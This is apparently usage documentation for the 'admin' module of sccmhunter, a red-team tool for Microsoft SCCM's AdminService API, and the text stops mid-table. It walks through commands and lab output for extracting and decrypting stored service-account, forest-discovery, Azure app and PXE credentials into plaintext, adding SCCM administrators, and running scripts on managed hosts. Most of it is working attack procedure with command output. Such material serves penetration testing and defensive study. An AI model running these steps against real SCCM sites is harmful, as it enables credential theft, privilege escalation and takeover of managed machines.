# Using the admin module

### Description

The admin module provides simulated command and control command line access to the SMS Provider's AdminService API. 

### Requirements

- Any (SMS Admins local group)

### Usage

#### NTLM auth (blocked in versions 2509++)
```
└─# python3 sccmhunter.py admin -u administrator -p P@ssw0rd -ip 10.10.100.9 -h
                                                                                                                                                                     
 Usage: sccmhunter admin [OPTIONS] COMMAND [ARGS]...                                                                                                                                           
                                                                                                                                                                                               
 Run administrative commands through the AdminService API.                                                                                                                                     
                                                                                                                                                                                               
╭─ Options ─────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────╮
│            -u          TEXT  Username                                                                                                                                                                                 │
│            -p          TEXT  Password or NTLM hash. (LM:NT)                                                                                                                                                           │
│ *          -ip         TEXT  IP address or hostname of site server [required]                                                                                                                                         │
│            -k                Use kerberos authentication                                                                                                                                                              │
│            -d          TEXT  Target domain name                                                                                                                                                                       │
│            -dc         TEXT  Target domain controller for Kerberos auth                                                                                                                                               │
│            -debug            Enable Verbose Logging                                                                                                                                                                   │
│            -au         TEXT  Optional script approval username                                                                                                                                                        │
│            -ap         TEXT  Optional script approval password                                                                                                                                                        │
│    --help  -h                Show this message and exit.                                                                                                                                                              │
╰───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯

```
#### Kerberos Authentication

Kerberos will work with a TGT or with a TGS (preferred). Use a tool like getST.py or similar to recover a .ccache for your SCCM admin account. The ST should be requested for the HTTP SPN of the primary site server.
```
➜  sccmhunter git:(main) ✗ export KRB5CCNAME=domainuser@http_sccm-sitesrv.unsigned-sh0rt.net@UNSIGNED-SH0RT.NET.ccache                                      
➜  sccmhunter git:(main) ✗ uv run sccmhunter.py admin -k -u domainuser -d unsigned-sh0rt.net -dc dc01.unsigned-sh0rt.net -ip sccm-sitesrv.unsigned-sh0rt.net
SCCMHunter v2.0.0 by @unsigned_sh0rt
[15:58:11] INFO     [!] Enter help for extra shell commands                                                                                                                                                              
() C:\ >> 
```

### Commands


```
Documented commands (use 'help -v' for verbose/'help <topic>' for details):

Credential Extraction Commands
======================================================================================================
decrypt               Decrypt provided encrypted blob                  decrypt [blob]                 
decryptEx             Decrypt provided blob with session key           decryptEx [session key] [blob] 
get_azurecreds        Extract Azure application cred blobs             get_azurecreds                 
get_azuretenant       Get Azure Tenant Info                            get_azuretenant                
get_creds             Extract encrypted cred blobs                     get_creds                      
get_forestkey         Extract forest discovery session key blobs       get_forestkey                 
get_pxepassword       Extract pxeboot encrypted cred blobs             get_pxepassword                
speak_to_the_manager  Dump policy credentials                          speak_to_the_manager           

Database Commands
=======================================================================================================
get_collection         Query for all (*) or single (id) collection(s)                                  
get_collectionmembers  Query for all members of a colection.                                           
get_device             Query specific device information                                               
get_lastlogon          Query for devices the target recently signed in                                 
get_puser              Query for devices the target is a primary user                                  
get_user               Query specific user information                                                 

Interface Commands
======================================================================================================
exit                  Exit the console.                                                               
interact              Target Device/Collection to Query               interact (device code)          

PostEx Commands
=========================================================================================================
add_admin                Add SCCM Admin                               add_admin (user) (sid)             
application              Run application on target                                                       
delete_admin             Remove SCCM Admin                            delete_admin (user)                
delete_script            Delete a script from the SCCM server.        delete_script (GUID)               
get_consoleinstaller     Show current version of SCCM                 get_consoleinstaller               
get_sccmversion          Show current version of SCCM                 get_sccmversion                    
get_script               Get a script from the SCCM server.           get_script (GUID)                  
list_scripts             List scripts.                                                                   
script                   Run script on target                         script (/path/to/script)           
show_admins              List admin users                             show_admins                        
show_consoleconnections  List console sessions and source             show_consoleconnections            
show_rbac                List users and their roles                   show_rbac                          

Situational Awareness Commands
======================================================================================================
administrators        Query local administrators on target                                            
cat                   Read file contents.                             cat (filename)                  
cd                    Change current working directory.                                               
console_users         Show total time any users has logged on to the target.                          
disk                  Show disk information on the target.                                            
environment           Show configured environment variables on target.                                
ipconfig              Run ipconfig on target                                                          
list_disk             Show drives mounted to the target system.                                       
ls                    List files in current working directory.                                        
osinfo                Show OS info of target system.                                                  
ps                    List running processes on target.                                               
services              List running services on target.                                                
sessionhunter                                                                                         
sessions              Show users with an active session on the target system.                         
shares                List file shares hosted on target.                                              
software              Show installed software on the target system.     
```

# decrypt
### Description
Attempts to decrypt a target blob recovered from the `get_creds` command. This command must be run while interacting with the primary site server. If the primary site server is not an active client and you are not interacting with it when it's run, this will fail. 

### Usage

decrypt 0C0100000B0000000....

### Example
1. Recover the ResourceID for the primary site server. The values for `Active` and `Client` must be `1` to show it's an active client.

```
(SMS00001) (C:\) >> get_device sccm-sitesrv
[15:24:51] INFO     ------------------------------------------                                                                                                                                                           
                    Active: 1                                                                                                                                                                                            
                    Client: 1                                                                                                                                                                                            
                    DistinguishedName: CN=SCCM-SITESRV,OU=Servers,DC=unsigned-sh0rt,DC...                                                                                                                                
                    FullDomainName: UNSIGNED-SH0RT.NET                                                                                                                                                                   
                    IPAddresses: 10.4.10.15                                                                                                                                                                              
                    LastLogonUserDomain: unsigned-sh0rt                                                                                                                                                                  
                    LastLogonUserName: domainuser                                                                                                                                                                        
                    Name: SCCM-SITESRV                                                                                                                                                                                   
                    OperatingSystemNameandVersion: Microsoft Windows NT Server 10.0                                                                                                                                      
                    PrimaryGroupID: 515                                                                                                                                                                                  
                    ResourceId: 16777223                                                                                                                                                                                 
                    ResourceNames: sccm-sitesrv.unsigned-sh0rt.net                                                                                                                                                       
                    SID: S-1-5-21-531490360-1700932310-1713712432-1110                                                                                                                                                   
                    SMSInstalledSites: 123                                                                                                                                                                               
                    SMSUniqueIdentifier: GUID:3B2F4620-9582-47F5-9065-12FD437131A1                                                                                                                                       
                    ------------------------------------------                                                                                                                                                           
(SMS00001) (C:\) >> 
```
2. Interact with the site server's `ResourceId`

```
(SMS00001) (C:\) >> interact 16777223
(16777223) (C:\) >> 
```

3. Pull a blob from the `get_creds` command. If the first few bytes of the blob start with something other than "0C01000..." this will not work as they're using a different encryption path.
```
(16777223) (C:\) >> get_creds
[15:27:05] INFO     Tasked SCCM to extract all encrypted credential blobs                                                                                                                                                
{
    "@odata.context": "https://sccm-sitesrv.unsigned-sh0rt.net/AdminService/wmi/$metadata#SMS_SCI_Reserved",
    "value": [
        {
            "AccountUsage": [
                "Software Distribution"
            ],
            "Reserved2": "0C0100000B000000010200000366000000A400002680D34AB4110FEC21BB9219BAED8D1F4CFF13B6C2A0EDCAF6A6E0B5B3C0FEE3C82DE7E1C96BE7F7AC12CC68E2A617E7B445A8D76311CB35E430C3C281CAA927C9D24F299446167B6115939CB7CC0503953E992BFF608D57E04C5D614093E52D6A247BDC64591254F98447B5A7FE225DC8E00CBABA949E476254CB652E4B56DB3D9CC8BA5D069A1FD256227B7FFA883EC750D2A384FCAD779C7CC88EB329A02ACBD08E4641CC06B950136250C946DC3711806BA733C35AF02861E8605F9E88FA8C42E1FC7BCA7649A5CA766EC8F05D2E910A2D7922FFF784A220AD86959291EA2E0D9DAD1240B69FCFE82C094E9A832211743FA21A6FCA96510BA7618C846EC46A9F6165360A46CF5635BD74828AA30C",
            "UserName": "unsigned-sh0rt\\sccm_naa"
        },
        {
            "AccountUsage": [
                "SMS_CLIENT_CONFIG_MANAGER"
            ],
            "Reserved2": "0C0100000B000000010200000366000000A400003AD9990FF3530AF893D4BD47D55C438554901D1480968D065BF2E3A41417F9740417B2D9D481E09259899FF766FD81882D431E154C083BE55DDDDB14033D7CB971AE801AF21B7D31134E9A698AEEA0E4275E0E32A6D879E28652973EC58DD745CA462C3BE0EA541680EA8244981FB0A69C60D5E5536FB797101E0DA3D258C37ADCC1B60D94266289B24758DAC81BA00D92135F45B46CAAAD2BB7077D01CA7FFC673F5F1CC640EDD21BF8A2317640E0BAF746D229177185B40DBEAD63BFD6B9D520ED12BC67A1DC82646A002ADAA9D43FB30A1969D583FFC32E7AFE10E62BCFD4FBC0D68600E33A18D222DBEB6B309CA258ED1D3EA6931FABC819E3390257B44D7E009865BAF6F19DE4D5B232D47F13EF",
            "UserName": "unsigned-sh0rt\\sccm_push"
        }
    ]
}
```
4. Decrypt the blob

```
(16777223) (C:\) >> decrypt 0C0100000B000000010200000366000000A400002680D34AB4110FEC21BB9219BAED8D1F4CFF13B6C2A0EDCAF6A6E0B5B3C0FEE3C82DE7E1C96BE7F7AC12CC68E2A617E7B445A8D76311CB35E430C3C281CAA927C9D24F299446167B6115939CB7CC0503953E992BFF608D57E04C5D614093E52D6A247BDC64591254F98447B5A7FE225DC8E00CBABA949E476254CB652E4B56DB3D9CC8BA5D069A1FD256227B7FFA883EC750D2A384FCAD779C7CC88EB329A02ACBD08E4641CC06B950136250C946DC3711806BA733C35AF02861E8605F9E88FA8C42E1FC7BCA7649A5CA766EC8F05D2E910A2D7922FFF784A220AD86959291EA2E0D9DAD1240B69FCFE82C094E9A832211743FA21A6FCA96510BA7618C846EC46A9F6165360A46CF5635BD74828AA30C
[15:45:43] INFO     Tasked SCCM to decrypt credential blob                                                                                                                                                               
[15:45:43] INFO     [+] Updates script created successfully with GUID c4a28ee9-947b-4495-8c9d-4b1c71908062.                                                                                                              
[15:45:44] INFO     [+] Script with guid c4a28ee9-947b-4495-8c9d-4b1c71908062 approved.                                                                                                                                  
[15:45:44] INFO     [+] Script with guid c4a28ee9-947b-4495-8c9d-4b1c71908062 executed.                                                                                                                                  
[15:46:15] INFO     [+] Got result:                                                                                                                                                                                      
[15:46:15] INFO     Password123                                                                                                                                                                                          
[15:46:16] INFO     [+] Script with GUID c4a28ee9-947b-4495-8c9d-4b1c71908062 deleted.                                                                                                                                   
(16777223) (C:\) >> 
```

# decryptEx
### Description
Decrypts a forest discovery account using a decrypted session key recovered by the `decrypt` command.

### Usage

decryptEx sessionkey blob

### Examples

1. Recover a forest discovery account's encrypted sessionkey blob with `get_forestkey`.

```
[15:48:21] INFO     Tasked SCCM to extract forest session key blobs                                                                                                                                                      
{
    "@odata.context": "https://sccm-sitesrv.unsigned-sh0rt.net/AdminService/wmi/$metadata#SMS_SCI_SCProperty",
    "value": [
        {
            "Value1": "LUDUS\\DOMAINADMIN",
            "Value2": "0C01000040000000010200001066000000A40000B8B6F7804EC94CF47283D8715CEBC4F077329F87DB85474E08ACA5D6E32C66604A5C278A274A59A33B54F00627F324B7B2B44C883A41ADFE25067D89D493CB540BA069AEBC8DE29B49783D1AE7739006BC67AE51F1BD9EFCE0875F82143EE4F6509309636D0663459ABF35D05763F59A10E4002073648933F34120FA0DB78A60B2D0402C1038BB7DB81A51F14AAEA7776D80DF5DA82436CD382876A14A4DB2FF2AE58EF9E6B1B268A09C083ED1E35235B8EB5D461C295B14AC159527CDA5A4F1836E0F3147E65F14C2917E6318A9F9DB6D7CB491335370B6EC88AB8DCE9E05A1B599C382D46BD2BA93C6DD1D9E6F4417C23A7D60DD5FABA773F15A2825CEA9A49ED911C046207B7E362D4D8B2430E267BC4985EF209A13BE303BBA52399E8F14E20202494FC936C297E5348583B1AF847E63B385956AC942CC3DA0DF98F12B5EAA5296D8615019570F098389B455BADD"
        }
    ]
}
```

2. After ensuring you're interacting with the site server, decrypt the previously recovered blob to recover the session key.
```
(16777223) (C:\) >> decrypt 0C01000040000000010200001066000000A40000B8B6F7804EC94CF47283D8715CEBC4F077329F87DB85474E08ACA5D6E32C66604A5C278A274A59A33B54F00627F324B7B2B44C883A41ADFE25067D89D493CB540BA069AEBC8DE29B49783D1AE7739006BC67AE51F1BD9EFCE0875F82143EE4F6509309636D0663459ABF35D05763F59A10E4002073648933F34120FA0DB78A60B2D0402C1038BB7DB81A51F14AAEA7776D80DF5DA82436CD382876A14A4DB2FF2AE58EF9E6B1B268A09C083ED1E35235B8EB5D461C295B14AC159527CDA5A4F1836E0F3147E65F14C2917E6318A9F9DB6D7CB491335370B6EC88AB8DCE9E05A1B599C382D46BD2BA93C6DD1D9E6F4417C23A7D60DD5FABA773F15A2825CEA9A49ED911C046207B7E362D4D8B2430E267BC4985EF209A13BE303BBA52399E8F14E20202494FC936C297E5348583B1AF847E63B385956AC942CC3DA0DF98F12B5EAA5296D8615019570F098389B455BADD
[15:49:04] INFO     Tasked SCCM to decrypt credential blob                                                                                                                                                               
[15:49:04] INFO     [+] Updates script created successfully with GUID 9a75f61f-ce4f-41d3-ab89-58876168230b.                                                                                                              
[15:49:05] INFO     [+] Script with guid 9a75f61f-ce4f-41d3-ab89-58876168230b approved.                                                                                                                                  
[15:49:05] INFO     [+] Script with guid 9a75f61f-ce4f-41d3-ab89-58876168230b executed.                                                                                                                                  
[15:49:21] INFO     [+] Got result:                                                                                                                                                                                      
[15:49:21] INFO     814729C17412CF23B5A3C76B47502DAF652C38769489920E6AEDFD744FC56BE5                                                                                                                                     
[15:49:22] INFO     [+] Script with GUID 9a75f61f-ce4f-41d3-ab89-58876168230b deleted.                                                                                                                                   
(16777223) (C:\) >> 
```

3. Pull the forest discovery account's encrypted password with `get_creds`

```
<snipped>
        },
        {
            "AccountUsage": [
                "SMS_AD_FOREST_DISCOVERY_MANAGER"
            ],
            "Reserved2": "B6B2B5427A007FC2F6C69889601CA1DE",
            "UserName": "LUDUS\\DOMAINADMIN"
        }
    ]
}
<snipped>
```
4. Use decryptEx to recover the plaintext password

```
(16777223) (C:\) >> decryptEx 814729C17412CF23B5A3C76B47502DAF652C38769489920E6AEDFD744FC56BE5 B6B2B5427A007FC2F6C69889601CA1DE
[15:51:43] INFO     Tasked SCCM to decrypt credential with session key blob                                                                                                                                              
[15:51:44] INFO     [+] Updates script created successfully with GUID a2479b29-99c5-433c-9ff7-b0f8e456f1ec.                                                                                                              
[15:51:44] INFO     [+] Script with guid a2479b29-99c5-433c-9ff7-b0f8e456f1ec approved.                                                                                                                                  
[15:51:45] INFO     [+] Script with guid a2479b29-99c5-433c-9ff7-b0f8e456f1ec executed.                                                                                                                                  
[15:52:16] INFO     [+] Got result:                                                                                                                                                                                      
[15:52:16] INFO     password                                                                                                                                                                                             
[15:52:16] INFO     [+] Script with GUID a2479b29-99c5-433c-9ff7-b0f8e456f1ec deleted.                                                                                                                                   
(16777223) (C:\) >> 
```

# get_azurecreds
### Description

Recovers encrypted credentials for the cloud princiapls created to enable cloud synchronization with Entra/Intune.

### Usage

get_azurecreds

### Example

```
() C:\ >> get_azurecreds
[16:00:16] INFO     Tasked SCCM to extract Azure app credential blobs                                                                                                                                                    
{
    "@odata.context": "https://sccm-sitesrv.unsigned-sh0rt.net/AdminService/wmi/$metadata#SMS_AAD_Application_Ex",
    "value": [
        {
            "ClientID": "2324----REDACTED---c8ad",
            "SecretKey": "0C01000028000000010200001066000000A40000E7384CBE3CEE5F169AFCEA26C9481556DED724D5FC0D76679A2B94D4CC6D3766ABD2222B8876B817933EEEA6F0E66F2F0FF98AA968D1278EBD1CD057213F4433C283454390852314AF61ADBCDD1877F59E64CB8B10B4C828574B6AA079D311C9A5DA89DCB10475C18CF032E498EDA409ADFCDFAA9D916C5EE9B09DB3007E7B673DE26F1D5631A521066D496F3ED831A6E746930D86F8A50FEDCF764416C49DEF8C19FBC1B1A6344D0A76941BA9404AC29CBCCA30B66B43B6CD3518B20BEF23C3ADDC4E2C9F0C52806539B0A31B9EF8D603A74BB32BBBC27166FAC6D1A2A2DA8F1C00F841D5235046D50106DC05A8056AF734F78790D09733411ACBF22515BE27115ED10C1BFACFA70201C1CDACEEE06087C595B98BFAB19CB51FAAABBB944C8B8E399A75461D45FC29D3B654490227DF"
        },
        {
            "ClientID": "5211e99----REDACTED----f236bfcf0",
            "SecretKey": "0C01000028000000010200001066000000A40000470FAF67416759BF08388E3430C6F33AA3059C27C3616D015F74DF31218C13B09B5A91BF385C4FC3901A658DCB2BDB2E19B6A873FCFB8BE9044E9455C2382717580DDD203A0F604AE535EAAA278E835657A69E39096FAC8F1DAE90D60B71F90F33E3852F1929402A74742CA97417ABC0BB7FC029C3E5B2BB41F2D081508E8EB9DEAD76746EC323A135E2987E0F72C3CDF02152E4B0D0BD7E588DD69D1D3015BBFE80A796B5DBD65223E88D5844EE33860D7A99EA310E37AF9E582406F1157F33E9D8C5A94E318542AD0438CFC843AAF786968881A0440F6EA793EFC37C3D90F013575C29098488662F0D0061C6E9E2D9E0434AAF18A502C5F8F502665C3A45BF028E0B9CA8EE7175FDBEA2D8175FBE50426E2451976C65474470117E5E82ECE996D7E09A5B8559F810D4DC7F9334DD3B"
        },
        {
            "ClientID": "85d3c5----REDACTED----b2fc8e78f24",
            "SecretKey": ""
        }
    ]
}
```

# get_azuretenant

### Description
Recovers any Azure TenantIDs associated with the SCCM deployment

### Usage

get_azuretenant

### Example
```
{
    "@odata.context": "https://sccm-sitesrv.unsigned-sh0rt.net/AdminService/wmi/$metadata#SMS_AAD_Tenant_Ex",
    "value": [
        {
            "Name": "garrett-foster",
            "TenantID": "5322AD----REDACTED----1C"
        }
    ]
}
() 
```

# get_creds
### Description
Recovers the encrypted blobs for the various service accounts in use by SCCM. The blobs may be decrypted using the `decrypt` or `decryptEx` command depending on the credential type.

### Usage

get_creds

### Example

```
() (C:\) >> get_creds
[16:03:10] INFO     Tasked SCCM to extract all encrypted credential blobs                                                                                                                                                
{
    "@odata.context": "https://sccm-sitesrv.unsigned-sh0rt.net/AdminService/wmi/$metadata#SMS_SCI_Reserved",
    "value": [
        {
            "AccountUsage": [
                "Software Distribution"
            ],
            "Reserved2": "0C0100000B000000010200000366000000A400002680D34AB4110FEC21BB9219BAED8D1F4CFF13B6C2A0EDCAF6A6E0B5B3C0FEE3C82DE7E1C96BE7F7AC12CC68E2A617E7B445A8D76311CB35E430C3C281CAA927C9D24F299446167B6115939CB7CC0503953E992BFF608D57E04C5D614093E52D6A247BDC64591254F98447B5A7FE225DC8E00CBABA949E476254CB652E4B56DB3D9CC8BA5D069A1FD256227B7FFA883EC750D2A384FCAD779C7CC88EB329A02ACBD08E4641CC06B950136250C946DC3711806BA733C35AF02861E8605F9E88FA8C42E1FC7BCA7649A5CA766EC8F05D2E910A2D7922FFF784A220AD86959291EA2E0D9DAD1240B69FCFE82C094E9A832211743FA21A6FCA96510BA7618C846EC46A9F6165360A46CF5635BD74828AA30C",
            "UserName": "unsigned-sh0rt\\sccm_naa"
        },
        {
            "AccountUsage": [
                "SMS_CLIENT_CONFIG_MANAGER"
            ],
            "Reserved2": "0C0100000B000000010200000366000000A400003AD9990FF3530AF893D4BD47D55C438554901D1480968D065BF2E3A41417F9740417B2D9D481E09259899FF766FD81882D431E154C083BE55DDDDB14033D7CB971AE801AF21B7D31134E9A698AEEA0E4275E0E32A6D879E28652973EC58DD745CA462C3BE0EA541680EA8244981FB0A69C60D5E5536FB797101E0DA3D258C37ADCC1B60D94266289B24758DAC81BA00D92135F45B46CAAAD2BB7077D01CA7FFC673F5F1CC640EDD21BF8A2317640E0BAF746D229177185B40DBEAD63BFD6B9D520ED12BC67A1DC82646A002ADAA9D43FB30A1969D583FFC32E7AFE10E62BCFD4FBC0D68600E33A18D222DBEB6B309CA258ED1D3EA6931FABC819E3390257B44D7E009865BAF6F19DE4D5B232D47F13EF",
            "UserName": "unsigned-sh0rt\\sccm_push"
        },
        {
            "AccountUsage": [
                "SMS_AD_FOREST_DISCOVERY_MANAGER"
            ],
            "Reserved2": "B6B2B5427A007FC2F6C69889601CA1DE",
            "UserName": "LUDUS\\DOMAINADMIN"
        }
    ]
}

```
# get_forestkey

### Description
Recovers the encrypted sessionkey used to decrypt the forest discovery account. This key can be decrypted using the `decrypt` command. To decrypt the forest discovery account's credential see the `decryptEx` command.

### Usage

get_forestkey

### Example

```
{
    "@odata.context": "https://sccm-sitesrv.unsigned-sh0rt.net/AdminService/wmi/$metadata#SMS_SCI_SCProperty",
    "value": [
        {
            "Value1": "LUDUS\\DOMAINADMIN",
            "Value2": "0C01000040000000010200001066000000A40000B8B6F7804EC94CF47283D8715CEBC4F077329F87DB85474E08ACA5D6E32C66604A5C278A274A59A33B54F00627F324B7B2B44C883A41ADFE25067D89D493CB540BA069AEBC8DE29B49783D1AE7739006BC67AE51F1BD9EFCE0875F82143EE4F6509309636D0663459ABF35D05763F59A10E4002073648933F34120FA0DB78A60B2D0402C1038BB7DB81A51F14AAEA7776D80DF5DA82436CD382876A14A4DB2FF2AE58EF9E6B1B268A09C083ED1E35235B8EB5D461C295B14AC159527CDA5A4F1836E0F3147E65F14C2917E6318A9F9DB6D7CB491335370B6EC88AB8DCE9E05A1B599C382D46BD2BA93C6DD1D9E6F4417C23A7D60DD5FABA773F15A2825CEA9A49ED911C046207B7E362D4D8B2430E267BC4985EF209A13BE303BBA52399E8F14E20202494FC936C297E5348583B1AF847E63B385956AC942CC3DA0DF98F12B5EAA5296D8615019570F098389B455BADD"
        }
    ]
}
```
# get_pxepassword
### Decription
Recovers the encrypted blob of the configured PXE boot password if it's in use. This blob can be decrypted using the `decrypt` command.

### Usage
get_pxepassword

### Example

```
() (C:\) >> get_pxepassword 
[16:06:44] INFO     Tasked SCCM to extract PXE boot password credential blobs                                                                                                                                            
{
    "@odata.context": "https://sccm-sitesrv.unsigned-sh0rt.net/AdminService/wmi/$metadata#SMS_SCI_SCProperty",
    "value": [
        {
            "PropertyName": "PXEPassword",
            "Value1": "0C0100000B000000010200001066000000A40000403F0EFFE0A90C06B56B8EE9346547241CC71E769BD625508A872FF63CF755F3BBB235987AFDB764E88DF0BEEDB8BA365AD79062346881612A16138DFACE4AAD29ED9DD931D9B1BD4AA00CE42023A6377FF0E2322EDD7AA4CB569F1375EB5D64193A0C87878B67FCD0BC64E5D3F1308007A75CF8261471969BF85E04B26BEE33F2A3BA1B8FEE78640D4A1B5A449AC2D189EF07FA9E7B47643D4BDAD1BE36A3AF631B49DF26E8E37A2637FF11BE1D49ED9AAEAD6C803C6046907289D91060DB334293D9CD4C88579845AA713A96512576845FACA0202256BEE4F99DAE13D74E58F7EBE67D38A2715F0C4AE7891270601AB60960C994CF5D689CABBC3F6E8CCAC7D6575A22AF2C56B0868650C5A2C88BC8"
        }
    ]
}
```
# speak_to_the_manager
### Description
Extracts and decrypt Network Access Account (NAA) and Task Sequence policies. If a NAA policy is discovered, the credenials will be visibile in stdout. Task sequences are saved locally for triage.

### Usage

speak_to_the_manager

### Example
```
() (C:\) >> speak_to_the_manager 
[16:08:26] INFO     Tasked SCCM to find a manager.                                                                                                                                                                       
[16:08:26] INFO     [*] Checking for NAA policies...                                                                                                                                                                     
[16:08:27] INFO     [+] Found NAA Policy                                                                                                                                                                                 
[16:08:27] INFO     [!] Network Access Account Username: unsigned-sh0rt\sccm_naa                                                                                                                                         
[16:08:27] INFO     [!] Network Access Account Password: Password123                                                                                                                                                     
[16:08:27] INFO     [*] Checking for Task Sequence policies...                                                                                                                                                           
[16:08:28] INFO     [+] Found Task Sequence policy                                                                                                                                                                       
[16:08:28] INFO     [+] task sequence policy saved to ts_sequence_bb2800d9995e4abd8851e31b22092794.xml                                                                                                                   
[16:08:28] INFO     [+] Found Task Sequence policy                                                                                                                                                                       
[16:08:28] INFO     [-] Could not format XML body. Policy body may be corrupted.                                                                                                                                         
[16:08:28] INFO     [+] task sequence policy saved to ts_sequence_fe83f0829017d8c5611a19ec150e867e.xml                                                                                                                   
() (C:\) >> 
```


# get_collection

### Description
The get_collection module can pull data regarding a single collection or recover all configured collections from the site server. Each query is demonstrated in the example below.

### Usage

get_collection        Query for all (*) or single (id) collection(s)

### Example
```
() (C:\) >> get_collection *
[19:56:18] INFO     [-] * collection(s) not found. Pulling collections from the API                                                                                                                                                    
[19:56:18] INFO     [*] Collecting collections...                                                                                                                                                                                      
[19:56:20] INFO     +----------------+---------------+--------------------------------+                                                                                                                                                
                    | CollectionID   |   MemberCount | Name                           |                                                                                                                                                
                    +================+===============+================================+                                                                                                                                                
                    | SMS00001       |            20 | All Systems                    |                                                                                                                                                
                    +----------------+---------------+--------------------------------+                                                                                                                                                
                    | SMS00002       |             4 | All Users                      |                                                                                                                                                
                    +----------------+---------------+--------------------------------+                                                                                                                                                
                    | SMS00003       |             0 | All User Groups                |                                                                                                                                                
                    +----------------+---------------+--------------------------------+                                                                                                                                                
                    | SMS00004       |             4 | All Users and User Groups      |                                                                                                                                                
                    +----------------+---------------+--------------------------------+                                                                                                                                                
                    | SMSOTHER       |             0 | All Custom Resources           |                                                                                                                                                
                    +----------------+---------------+--------------------------------+                                                                                                                                                
                    | SMS000US       |             2 | All Unknown Computers          |                                                                                                                                                
                    +----------------+---------------+--------------------------------+                                                                                                                                                
                    | SMS000PS       |             1 | All Provisioning Devices       |                                                                                                                                                
                    +----------------+---------------+--------------------------------+                                                                                                                                                
                    | SMS000KM       |             0 | Co-management Eligible Devices |                                                                                                                                                
                    +----------------+---------------+--------------------------------+                                                                                                                                                
                    | SMSDM001       |             0 | All Mobile Devices             |                                                                                                                                                
                    +----------------+---------------+--------------------------------+                                                                                                                                                
                    | SMSDM003       |            16 | All Desktop and Server Clients |                                                                                                                                                
                    +----------------+---------------+--------------------------------+                                                                                                                                                
() (C:\) >> get_collection SMS00001
[19:56:27] INFO     --------------------------------------                                                                                                                                                                             
                        CollectionID: SMS00001                                                                                                                                                                                         
                        CollectionType: 2                                                                                                                                                                                              
                        IsBuiltIn: True                                                                                                                                                                                                
                        LimitToCollectionName: None                                                                                                                                                                                    
                        MemberClassName: SMS_CM_RES_COLL_SMS00001                                                                                                                                                                      
                        MemberCount: 20                                                                                                                                                                                                
                        Name: All Systems                                                                                                                                                                                              
                        ------------------------------------------                                                                                                                                                                     
() (C:\) >> 
```

# get_collectionmembers

Lists the members of a given collection. 

### Description

### Usage
get_collectionmembers 

### Exampple
```
() (C:\) >> get_collectionmembers SMS00002
[14:47:37] INFO     +----------------------------------------------+                                                                                                                                      
                    | Name                                         |                                                                                                                                      
                    +==============================================+                                                                                                                                      
                    | unsigned-sh0rt\Administrator (Administrator) |                                                                                                                                      
                    +----------------------------------------------+                                                                                                                                      
                    | unsigned-sh0rt\domainadmin (domainadmin)     |                                                                                                                                      
                    +----------------------------------------------+                                                                                                                                      
                    | unsigned-sh0rt\domainuser (domainuser)       |                                                                                                                                      
                    +----------------------------------------------+                                                                                                                                      
                    | unsigned-sh0rt\localuser (localuser)         |                                                                                                                                      
                    +----------------------------------------------+                                                                                                                                      
                    | unsigned-sh0rt\sccm_naa (sccm_naa)           |                                                                                                                                      
                    +----------------------------------------------+                                                                                                                                      
                    | unsigned-sh0rt\sccm_push (sccm_push)         |                                                                                                                                      
                    +----------------------------------------------+                                                                                                                                      
                    | unsigned-sh0rt\sqlsccmsvc (sqlsccmsvc)       |                                                                                                                                      
                    +----------------------------------------------+                                                                                                                                      
                    | unsigned-sh0rt\Administrator (Administrator) |                                                                                                                                      
                    +----------------------------------------------+                                                                                                                                      
                    | unsigned-sh0rt\domainadmin (domainadmin)     |                                                                                                                                      
                    +----------------------------------------------+                                                                                                                                      
                    | unsigned-sh0rt\domainuser (domainuser)       |                                                                                                                                      
                    +----------------------------------------------+                                                                                                                                      
                    | unsigned-sh0rt\localuser (localuser)         |                                                                                                                                      
                    +----------------------------------------------+                                                                                                                                      
                    | unsigned-sh0rt\sccm_naa (sccm_naa)           |                                                                                                                                      
                    +----------------------------------------------+                                                                                                                                      
                    | unsigned-sh0rt\sccm_push (sccm_push)         |                                                                                                                                      
                    +----------------------------------------------+                                                                                                                                      
                    | unsigned-sh0rt\sqlsccmsvc (sqlsccmsvc)       |                                                                                                                                      
                    +----------------------------------------------+                                                                                                                                      
() (C:\) >> 
```
# get_device

### Description

The get_device command will query the site server for a provided hostname. If the request is the first time the host has been queried, the data is pulled from the API. Otherwise, the results are stored in a local database to avoid unnecessary queries.
### Usage

get_device [hostname]

### Example
```
() (C:\) >> get_device mp
[19:55:52] INFO     [*] Collecting device...                                                                                                                                                                                           
[19:55:53] INFO     [+] Device found.                                                                                                                                                                                                  
[19:55:53] INFO     ------------------------------------------                                                                                                                                                                         
                    Active: 1                                                                                                                                                                                                          
                    Client: 1                                                                                                                                                                                                          
                    DistinguishedName: CN=MP,OU=SCCM_SiteSystems,DC=internal,DC=lab                                                                                                                                                    
                    FullDomainName: INTERNAL.LAB                                                                                                                                                                                       
                    IPAddresses: 10.10.100.13                                                                                                                                                                                          
                    LastLogonUserDomain: None                                                                                                                                                                                          
                    LastLogonUserName: None                                                                                                                                                                                            
                    Name: MP                                                                                                                                                                                                           
                    OperatingSystemNameandVersion: Microsoft Windows NT Server 10.0                                                                                                                                                    
                    PrimaryGroupID: 515                                                                                                                                                                                                
                    ResourceId: 16777219                                                                                                                                                                                               
                    ResourceNames: mp.internal.lab                                                                                                                                                                                     
                    SID: S-1-5-21-4004054868-2969153893-1580793631-1106                                                                                                                                                                
                    SMSInstalledSites: LAB                                                                                                                                                                                             
                    SMSUniqueIdentifier: GUID:D78C19DA-D4ED-474F-88D4-1566B96F2732                                                                                                                                                     
                    ------------------------------------------                                                                                                                                                                         
() (C:\) >> 
```
# get_lastlogon

### Description
The get_lastlogon command will query the site for every client the provided user account was the last logged on user. 

### Usage

get_lastlogon [name]

### Example
```
() (C:\) >> get_lastlogon administrator
[19:57:23] INFO     [*] Collecting devices...                                                                                                                                                                                          
[19:57:25] INFO     +------------------+-----------------------+---------------------+----------+--------------+-----------------------+                                                                                               
                    | FullDomainName   | LastLogonUserDomain   | LastLogonUserName   | Name     |   ResourceId | ResourceNames         |                                                                                               
                    +==================+=======================+=====================+==========+==============+=======================+                                                                                               
                    | INTERNAL.LAB     | LAB                   | administrator       | DP       |     16777221 | dp.internal.lab       |                                                                                               
                    +------------------+-----------------------+---------------------+----------+--------------+-----------------------+                                                                                               
                    | INTERNAL.LAB     | LAB                   | administrator       | PC01     |     16777222 | pc01.internal.lab     |                                                                                               
                    +------------------+-----------------------+---------------------+----------+--------------+-----------------------+                                                                                               
